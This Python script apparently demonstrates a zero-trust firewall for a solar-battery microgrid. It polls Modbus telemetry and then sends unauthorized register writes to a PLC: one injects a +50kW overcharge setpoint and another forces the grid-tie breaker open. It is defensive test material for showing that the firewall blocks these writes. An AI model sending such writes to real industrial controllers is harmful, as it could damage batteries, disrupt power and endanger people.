import argparse
import sys
import time
from pymodbus.client import ModbusTcpClient

def main():
    parser = argparse.ArgumentParser(
        description="Solar-BESS Microgrid EMS Polling & Cyber-Attack Demo Client"
    )
    parser.add_argument(
        "--host",
        default="127.0.0.1",
        help="Target IP address (default: 127.0.0.1)",
    )
    parser.add_argument(
        "--port",
        type=int,
        default=5021,
        choices=[5020, 5021],
        help="Target Modbus TCP port: 5020 (Unprotected PLC) or 5021 (Zero-Trust Firewall) [default: 5021]",
    )
    args = parser.parse_args()

    mode = "PROTECTED (Zero-Trust Firewall)" if args.port == 5021 else "UNPROTECTED (Direct PLC)"
    print(f"============================================================")
    print(f"Target: {args.host}:{args.port} | Mode: {mode}")
    print(f"============================================================\n")

    client = ModbusTcpClient(args.host, port=args.port)
    if not client.connect():
        print(f"[ERROR] Failed to connect to {args.host}:{args.port}. Ensure the target service is running.")
        sys.exit(1)

    try:
        # Phase 1: Legitimate EMS Telemetry Polling (FC 0x03)
        print("--- PHASE 1: Normal EMS Polling (FC 0x03) ---")
        for _ in range(3):
            rr = client.read_holding_registers(address=0, count=5, slave=1)
            if rr.isError():
                print(f"EMS Read Error -> {rr}")
            else:
                pv, soc, sp, brk, temp = rr.registers
                brk_state = "CLOSED" if brk == 1 else "OPEN"
                print(
                    f"EMS Read -> PV: {pv}kW | SoC: {soc}% | "
                    f"Setpoint: {sp - 50:+d}kW | Breaker: {brk_state} | Temp: {temp}C"
                )
            time.sleep(2)

        # Phase 2: Unauthorized Overcharge Setpoint Injection (FC 0x06)
        print("\n--- PHASE 2: Simulated Unauthorized Write Attack (FC 0x06) ---")
        print("Injecting malicious +50kW continuous charge command (raw=100)...")
        wr_setpoint = client.write_register(address=2, value=100, slave=1)
        if wr_setpoint.isError():
            print(f"[BLOCKED BY FIREWALL] Modbus Exception returned -> {wr_setpoint}")
        else:
            print("[ATTACK SUCCEEDED] Malicious +50kW setpoint accepted by PLC!")

        time.sleep(4)
        rr = client.read_holding_registers(address=0, count=5, slave=1)
        if not rr.isError():
            print(f"Post-Attack Telemetry -> SoC: {rr.registers[1]}% | Setpoint: {rr.registers[2] - 50:+d}kW | Temp: {rr.registers[4]}C")

        # Phase 3: Unauthorized Grid-Tie Breaker Trip (FC 0x06)
        print("\n--- PHASE 3: Simulated Unauthorized Breaker Trip (FC 0x06) ---")
        print("Forcing Grid-Tie Breaker OPEN (writing 0 to register 40004)...")
        wr_breaker = client.write_register(address=3, value=0, slave=1)
        if wr_breaker.isError():
            print(f"[BLOCKED BY FIREWALL] Modbus Exception returned -> {wr_breaker}")
        else:
            print("[ATTACK SUCCEEDED] Grid-Tie Breaker forced OPEN (Microgrid Islanded)!")

    finally:
        client.close()
        print("\nDemo sequence complete.")

if __name__ == "__main__":
    main()
